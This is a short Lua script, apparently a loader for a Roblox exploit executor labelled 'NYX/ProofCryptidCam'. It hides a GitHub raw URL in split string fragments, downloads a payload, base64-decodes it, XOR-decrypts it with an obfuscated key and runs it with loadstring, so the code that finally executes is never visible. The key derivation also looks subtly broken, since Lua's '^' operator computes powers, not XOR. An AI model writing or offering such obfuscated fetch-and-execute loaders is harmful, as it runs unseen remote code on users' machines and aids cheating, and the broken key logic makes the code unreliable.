local _u="https://raw.githu".."busercontent.com/".."N4XI/proof-crypti".."d-cam/main/payloa".."d.dat"
local _ka={193,158,208,82,64,195,90,90,113,243,79,53,163,63,77,87,89,57,112,166}
local _kb={95,0,242,101,75,200,181,165,128,246,225,26,151,75,77,208,12,37,168,249,129,158,246,136}
local _kc={45,89,72,0,139,10,170,245,81,217,241,78,87,211,161,129,113,247,144,201}
local _k={}
for i=1,#_ka do _k[i]=_ka[i] end
for i=1,#_kb do _k[#_k+1]=_kb[i]^0x5A end
for i=1,#_kc do _k[#_k+1]=_kc[i]^0xA5 end
local _raw=game:HttpGet(_u)
_raw=_raw:gsub("%s+","")
local _dec=base64_decode(_raw)
local _out={}
local _n=#_k
for i=1,#_dec do
  local j=(i-1)%_n+1
  _out[i]=string.char(bit32.bxor(string.byte(_dec,i),_k[j]))
end
local _src=table.concat(_out)
local _fn,_err=loadstring(_src,"@NYX/ProofCryptidCam")
if not _fn then error("NYX loader: "..tostring(_err)) end
return _fn()